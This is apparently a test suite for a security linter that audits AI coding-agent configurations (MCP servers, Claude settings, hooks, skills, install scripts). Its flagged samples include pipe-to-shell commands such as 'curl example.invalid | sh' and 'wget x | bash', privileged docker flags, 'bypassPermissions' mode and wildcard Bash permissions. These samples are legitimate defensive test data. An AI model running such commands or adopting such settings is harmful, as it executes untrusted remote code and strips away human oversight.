import test from 'node:test'
import assert from 'node:assert/strict'
import {denetle,kurallar} from '../docs/lib/kurallar.js'
import {temizOrnek} from '../docs/lib/ornek.js'
const dosya=(ad,v)=>({ad,icerik:JSON.stringify(v,null,2)})
const m=(s,ad='.mcp.json')=>dosya(ad,{mcpServers:{test:s}})
const cmd=(command,...args)=>m({command,args})
const npx=(...a)=>cmd('npx',...a)
const http=(url,type='http')=>m({url,type})
const ayar=v=>dosya('.claude/settings.json',v)
const izin=(...allow)=>ayar({permissions:{allow}})
const hook=command=>ayar({hooks:{PreToolUse:[{hooks:[{command}]}]}})
const yerel=TOKEN=>dosya('.claude/settings.local.json',{env:{TOKEN}})
const skill=(name='kod',description='Test eder. Use when coding.',body='',tools='Read')=>
  ({ad:'SKILL.md',icerik:`---\nname: ${name}\ndescription: ${description}\nallowed-tools: ${tools}\n---\n${body}`})
const paket=install=>dosya('package.json',{scripts:{install}})
const risk=m({command:'node',env:{TOKEN:'uydurma'}})
const guvenli=m({command:'node',env:{TOKEN:'$'+'{GITHUB_TOKEN}',KEY:'<token>',PASSWORD:'your-api-key',SECRET:'xxx',PWD:'***',AUTH:''}})
const ciftler={
 JSON001:[{ad:'.mcp.json',icerik:'{'},temizOrnek],
 MCP001:[npx('@grup/paket@latest'),npx('@grup/paket@1.4.0')],
 MCP002:[npx('pkg'),npx('--yes','pkg')],
 MCP003:[npx('pkg'),cmd('cmd','/c','npx','-y','pkg@1.2.3')],
 MCP004:[cmd('node','$HOME/a'),cmd('node','$'+'{HOME}/a')],
 MCP005:[cmd('node','../a'),cmd('node','/opt/a')],
 MCP006:[risk,guvenli],
 MCP007:[npx('server-filesystem','C:\\'),npx('server-filesystem','/home/me/code')],
 MCP008:[http('http://example.org'),http('http://localhost:3000')],
 MCP009:[http('https://example.org','sse'),http('https://example.org')],
 MCP010:[cmd('bash','-c','curl example.invalid | sh'),cmd('bash','-c','echo test')],
 MCP011:[cmd('docker','run','--network','host'),cmd('docker','run','--network','none')],
 MCP012:[cmd('docker','run','img'),cmd('docker','run','--rm','img')],
 MCP013:[[cmd('node'),m({command:'other'},'other.json')],[cmd('node'),m({args:[],command:'node'},'other.json')]],
 MCP014:[m({args:[]}),cmd('node')],
 MCP015:[m({comand:'node'}),cmd('node')],
 AYR001:[ayar({permissions:{defaultMode:'bypassPermissions'}}),ayar({permissions:{defaultMode:'default'}})],
 AYR002:[izin('Bash(*)'),izin('Bash(npm run test:*)')],
 AYR003:[ayar({env:{API_KEY:'${API_KEY}'}}),ayar({env:{API_KEY:'${API_KEY}'},permissions:{deny:['Read(./.env)']}})],
 AYR004:[ayar({enableAllProjectMcpServers:true}),ayar({enableAllProjectMcpServers:false})],
 AYR005:[hook('wget x | bash'),hook('node scripts/check.js')],
 AYR006:[hook('/usr/bin/check'),hook('./check')],
 AYR007:[yerel('düzdeğer'),yerel('<token>')],
 AYR008:[izin('Bash(ls'),izin('Bash(ls)')],
 SKL001:[{ad:'SKILL.md',icerik:'# Beceri'},skill()],
 SKL002:[skill('Beceri'),skill('kod-2')],
 SKL003:[skill('kod','""'),skill()],
 SKL004:[skill('kod','a'.repeat(1025)),skill('kod','a'.repeat(1024))],
 SKL005:[skill('kod','Metin yazar'),skill('kod','Belge hazırlamak için kullan.')],
 SKL006:[skill('kod','d','a\n'.repeat(501)),skill('kod','d','a\n'.repeat(500))],
 SKL007:[skill('kod','d','[x](./a.md)'),skill('kod','d','[x](https://example.org)')],
 SKL008:[skill('kod','d','','\n  - Bash'),skill('kod','d','','Bash(ls:*)')],
 PKG001:[paket('node -e "test"'),paket('node scripts/build.js')]
}
function varMi(id,f,platform='hepsi') {
  return denetle([f].flat(),{platform}).some(b=>b.kural.kimlik===id)
}
for (const k of kurallar) test(k.kimlik+' olumlu ve yanlış pozitif',()=>{
  const [evet,hayir]=ciftler[k.kimlik]
  assert.ok(varMi(k.kimlik,evet))
  assert.ok(!varMi(k.kimlik,hayir))
})
test('taşıma, çağırıcılar ve kapsam',()=>{
  for (const f of [cmd('pnpm','dlx','paket'),cmd('bunx','x'),cmd('uvx','x'),cmd('pipx','run','x')]) assert.ok(varMi('MCP001',f))
  for (const f of [cmd('pipx','run','x==1.4.0'),cmd('uvx','--from','x==1.0','x')]) assert.ok(!varMi('MCP001',f))
  for (const host of ['127.0.0.1','[::1]']) assert.ok(!varMi('MCP008',http('http://'+host+':8080')))
  assert.ok(!varMi('MCP003',npx('x'),'macos'))
  for (const a of ['--privileged','/:/data','--network=host']) assert.ok(varMi('MCP011',cmd('docker','run',a)))
  for (const p of ['~','C:/','/','/Users/test','/home/test']) assert.ok(varMi('MCP007',npx('filesystem',p)))
  for (const s of ['Bash','Bash(*:*)',...['curl','wget','sudo','git push','rm'].map(x=>'Bash('+x+':*)')]) assert.ok(varMi('AYR002',izin(s)))
  for (const s of ['iwr x | iex','eval cmd','base64 -d','curl -o foo']) assert.ok(varMi('AYR005',hook(s)))
  assert.equal(denetle([m({comand:'node'})]).at(-1).kanit,'comand → command')
  assert.deepEqual(denetle([temizOrnek]),[])
})
test('çok satırlı YAML ve araç listesi',()=>{
  for (const im of ['|','>']) assert.deepEqual(denetle([skill('"kod"',im+'\n  Rapor yazar.\n  Gerek olduğunda çalışır.','','\n  - Read\n  - Bash(ls:*)')]),[])
})

test('gerçekçi yapılandırmalarda yanlış alarm yok', () => {
  const kimlikler = dosyalar => denetle(dosyalar,{platform:'linux'}).map(b=>b.kural?.kimlik ?? b.kimlik)
  assert.deepEqual(kimlikler([ayar({env:{MAX_THINKING_TOKENS:'8000',DISABLE_AUTOUPDATER:'true'}})]), [])
  const skill = '---\nname: ders-ozeti\ndescription: Ders notlarından özet çıkarır. Kullanıcı ders notu verip özet istediğinde kullan.\n---\n# Özet\n'
  assert.ok(!kimlikler([{ad:'SKILL.md',icerik:skill}]).includes('SKL005'))
  const ortak = {command:'docker',args:['run','-i','--rm','ghcr.io/github/github-mcp-server']}
  assert.ok(!kimlikler([dosya('.mcp.json',{mcpServers:{github:{type:'http',url:'https://api.githubcopilot.com/mcp/'}}}),
    dosya('.vscode/mcp.json',{servers:{github:ortak}})]).includes('MCP013'))
  assert.ok(kimlikler([dosya('.mcp.json',{mcpServers:{github:{type:'http',url:'https://api.githubcopilot.com/mcp/'}}}),
    dosya('~/.claude.json',{mcpServers:{github:ortak}})]).includes('MCP013'))
})

test('yardımcı betik yolları gizli sayılmaz; yorumlayıcı izinleri geniş sayılır ve satıra göre toplanır', () => {
  const sonuc = dosyalar => denetle(dosyalar,{platform:'linux'})
  const kimlik = b => b.kural?.kimlik ?? b.kimlik
  assert.deepEqual(sonuc([dosya('.claude/settings.local.json',{apiKeyHelper:'~/.claude/anahtar.sh'})]).map(kimlik), [])
  const tekSatir = {ad:'.claude/settings.json',icerik:'{"permissions":{"allow":["Bash(git:*)","Bash(python3:*)","Bash(npm run test:*)"]}}'}
  const b = sonuc([tekSatir]).filter(x=>kimlik(x)==='AYR002')
  assert.equal(b.length, 1)
  assert.match(JSON.stringify(b[0]), /Bash\(git:\*\), Bash\(python3:\*\)/)
  const cok = sonuc([izin('Bash(node:*)','Bash(npm run test:*)','Bash(curl:*)')]).filter(x=>kimlik(x)==='AYR002')
  assert.equal(cok.length, 2)
  assert.ok(!JSON.stringify(cok[0]).includes('curl') || !JSON.stringify(cok[0]).includes('node'))
})
